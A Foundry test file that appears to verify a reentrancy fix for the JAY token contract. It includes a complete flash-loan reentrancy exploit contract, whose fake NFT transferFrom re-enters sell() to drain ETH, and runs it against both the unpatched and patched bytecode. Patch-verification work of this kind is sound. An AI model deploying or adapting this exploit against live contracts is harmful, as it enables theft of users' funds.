// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.10;

import "forge-std/Test.sol";
import "./../interface.sol";

// Patch verification for the JAY (JayPeggers, Dec 2022) reentrancy.
//
// The fix (patch/fix.diff): buyJay, sell, buyJayNoNFT and buyNFTs share one
// nonReentrant lock (a bool in an appended storage slot). The patched runtime in
// patch/runtime/<address>.hex is the patched source (patch/src/JAY.sol) compiled with
// the on-chain contract's exact compiler settings; it is built by crypto-training's
// scripts/build-poc-patch.mjs and is the same code the EVM Playground runs in
// "Patched" mode.
//
// Run offline: _shared/run_poc.sh 2022-12-JAY_exp --match-path test/JAY_patch.sol -vv

interface IJayPatched {
    function buyJay(
        address[] memory erc721TokenAddress,
        uint256[] memory erc721Ids,
        address[] memory erc1155TokenAddress,
        uint256[] memory erc1155Ids,
        uint256[] memory erc1155Amounts
    ) external payable;
    function buyJayNoNFT() external payable;
    function sell(uint256 value) external;
    function balanceOf(address account) external view returns (uint256);
    function totalSupply() external view returns (uint256);
    function ETHtoJAY(uint256 value) external view returns (uint256);
    function JAYtoETH(uint256 value) external view returns (uint256);
}

IJayPatched constant JAY = IJayPatched(0xf2919D1D80Aff2940274014bef534f7791906FF2);
IBalancerVault constant BALANCER_VAULT = IBalancerVault(0xBA12222222228d8Ba445958a75a0704d566BF2C8);
IWETH constant WETH_TOKEN = IWETH(payable(0xC02aaA39b223FE8D0A0e5C4F27eAD9083C756Cc2));

/// The DeFiHackLabs attack from test/JAY_exp.sol (it runs inline in the test contract
/// there), moved into its own contract so it can run against both versions.
contract JAYAttacker {
    uint256 constant BORROWED_ETH = 72.5 ether;

    function run() external {
        address[] memory tokens = new address[](1);
        tokens[0] = address(WETH_TOKEN);
        uint256[] memory amounts = new uint256[](1);
        amounts[0] = BORROWED_ETH;
        BALANCER_VAULT.flashLoan(address(this), tokens, amounts, "");
    }

    function receiveFlashLoan(IERC20[] memory, uint256[] memory amounts, uint256[] memory, bytes memory) external {
        require(msg.sender == address(BALANCER_VAULT));
        WETH_TOKEN.withdraw(amounts[0]);

        JAY.buyJay{value: 22 ether}(
            new address[](0), new uint256[](0), new address[](0), new uint256[](0), new uint256[](0)
        );

        address[] memory erc721TokenAddress = new address[](1);
        erc721TokenAddress[0] = address(this);
        uint256[] memory erc721Ids = new uint256[](1);
        erc721Ids[0] = 0;

        JAY.buyJay{value: 50.5 ether}(
            erc721TokenAddress, erc721Ids, new address[](0), new uint256[](0), new uint256[](0)
        );
        JAY.sell(JAY.balanceOf(address(this)));
        JAY.buyJay{value: 3.5 ether}(
            new address[](0), new uint256[](0), new address[](0), new uint256[](0), new uint256[](0)
        );
        JAY.buyJay{value: 8 ether}(
            erc721TokenAddress, erc721Ids, new address[](0), new uint256[](0), new uint256[](0)
        );
        JAY.sell(JAY.balanceOf(address(this)));

        WETH_TOKEN.deposit{value: BORROWED_ETH}();
        WETH_TOKEN.transfer(address(BALANCER_VAULT), BORROWED_ETH);
    }

    // The fake "ERC721": re-enters JAY.sell() before buyJay's _mint.
    function transferFrom(address, address, uint256) external {
        JAY.sell(JAY.balanceOf(address(this)));
    }

    receive() external payable {}
}

/// A minimal honest ERC721 for the functionality test: transferFrom really moves the token.
contract MockNFT {
    mapping(uint256 => address) public ownerOf;
    mapping(address => mapping(address => bool)) public isApprovedForAll;

    function setApprovalForAll(address operator, bool approved) external {
        isApprovedForAll[msg.sender][operator] = approved;
    }

    function mint(address to, uint256 id) external {
        ownerOf[id] = to;
    }

    function transferFrom(address from, address to, uint256 id) external {
        require(ownerOf[id] == from, "not owner");
        require(msg.sender == from || isApprovedForAll[from][msg.sender], "not approved");
        ownerOf[id] = to;
    }
}

contract JAYPatchTest is Test {
    string constant PATCHED_RUNTIME = "patch/runtime/0xf2919d1d80aff2940274014bef534f7791906ff2.hex";
    // The patch appends `bool locked` after the last state variable (nextFeeUpdate, slot 13).
    bytes32 constant LOCK_SLOT = bytes32(uint256(14));

    function setUp() public {
        vm.createSelectFork("http://127.0.0.1:8545", 16_288_199);
        vm.label(address(JAY), "JAY");
        vm.label(address(BALANCER_VAULT), "BALANCER_VAULT");
        vm.label(address(WETH_TOKEN), "WETH");
    }

    function _applyPatch() internal {
        vm.etch(address(JAY), vm.parseBytes(vm.trim(vm.readFile(PATCHED_RUNTIME))));
    }

    /// Control: the unpatched JAY is drained (same attack, same fork block).
    function test_vulnerable_exploitDrainsVault() public {
        uint256 jayBefore = address(JAY).balance;
        JAYAttacker attacker = new JAYAttacker();
        attacker.run();
        emit log_named_decimal_uint("vulnerable: attacker profit (ETH)", address(attacker).balance, 18);
        emit log_named_decimal_uint("vulnerable: JAY balance before", jayBefore, 18);
        emit log_named_decimal_uint("vulnerable: JAY balance after", address(JAY).balance, 18);
        assertGt(address(attacker).balance, 15 ether, "vulnerable JAY should be drained");
        assertLt(address(JAY).balance + 15 ether, jayBefore, "JAY lost its ETH");
    }

    /// The patched contract: the nested sell() hits the lock and the whole attack reverts.
    function test_patched_exploitBlocked() public {
        _applyPatch();
        assertEq(vm.load(address(JAY), LOCK_SLOT), bytes32(0), "lock slot starts free");
        uint256 jayBefore = address(JAY).balance;
        uint256 supplyBefore = JAY.totalSupply();
        JAYAttacker attacker = new JAYAttacker();

        vm.expectRevert("ReentrancyGuard: reentrant call");
        attacker.run();

        emit log_named_decimal_uint("patched: attacker profit (ETH)", address(attacker).balance, 18);
        emit log_named_decimal_uint("patched: JAY balance before", jayBefore, 18);
        emit log_named_decimal_uint("patched: JAY balance after", address(JAY).balance, 18);
        assertEq(address(attacker).balance, 0, "attacker gains nothing");
        assertEq(address(JAY).balance, jayBefore, "JAY keeps all its ETH");
        assertEq(JAY.totalSupply(), supplyBefore, "no JAY minted or burned");
    }

    /// Honest trading through every guarded function still works, the price is the same
    /// curve as before, and the lock is released after each call.
    function test_patched_buySellStillWork() public {
        _applyPatch();
        address alice = makeAddr("alice");
        vm.deal(alice, 10 ether);

        // buyJayNoNFT: 85% of ETHtoJAY at the post-deposit balance.
        uint256 balBefore = address(JAY).balance;
        uint256 expectNoNFT = (1 ether * JAY.totalSupply() / balBefore) * 85 / 100;
        vm.prank(alice);
        JAY.buyJayNoNFT{value: 1 ether}();
        uint256 got1 = JAY.balanceOf(alice);
        assertEq(got1, expectNoNFT, "buyJayNoNFT mints at the curve price");

        // buyJay with a real ERC721 transfer: the NFT moves to JAY and JAY is minted.
        MockNFT nft = new MockNFT();
        nft.mint(alice, 7);
        address[] memory addrs = new address[](1);
        addrs[0] = address(nft);
        uint256[] memory ids = new uint256[](1);
        ids[0] = 7;
        vm.prank(alice);
        nft.setApprovalForAll(address(JAY), true);
        uint256 expectNFT = (1 ether * JAY.totalSupply() / address(JAY).balance) * 97 / 100;
        vm.prank(alice);
        JAY.buyJay{value: 1 ether}(addrs, ids, new address[](0), new uint256[](0), new uint256[](0));
        assertEq(nft.ownerOf(7), address(JAY), "NFT transferred to the vault");
        uint256 got2 = JAY.balanceOf(alice) - got1;
        assertEq(got2, expectNFT, "buyJay mints at the curve price");
        assertEq(vm.load(address(JAY), LOCK_SLOT), bytes32(0), "lock released after buyJay");

        // sell: burns and pays 90% of JAYtoETH.
        uint256 all = JAY.balanceOf(alice);
        uint256 expectEth = JAY.JAYtoETH(all) * 90 / 100;
        uint256 aliceEth = alice.balance;
        vm.prank(alice);
        JAY.sell(all);
        assertEq(JAY.balanceOf(alice), 0, "JAY burned");
        assertEq(alice.balance - aliceEth, expectEth, "seller paid 90% of JAYtoETH");
        assertEq(vm.load(address(JAY), LOCK_SLOT), bytes32(0), "lock released after sell");
        emit log_named_decimal_uint("patched: alice JAY bought", all, 18);
        emit log_named_decimal_uint("patched: alice ETH back from sell", expectEth, 18);

        // LOCK_SLOT really is the lock: with it set, every guarded entry point refuses.
        vm.store(address(JAY), LOCK_SLOT, bytes32(uint256(1)));
        vm.prank(alice);
        vm.expectRevert("ReentrancyGuard: reentrant call");
        JAY.buyJayNoNFT{value: 1 ether}();
    }
}
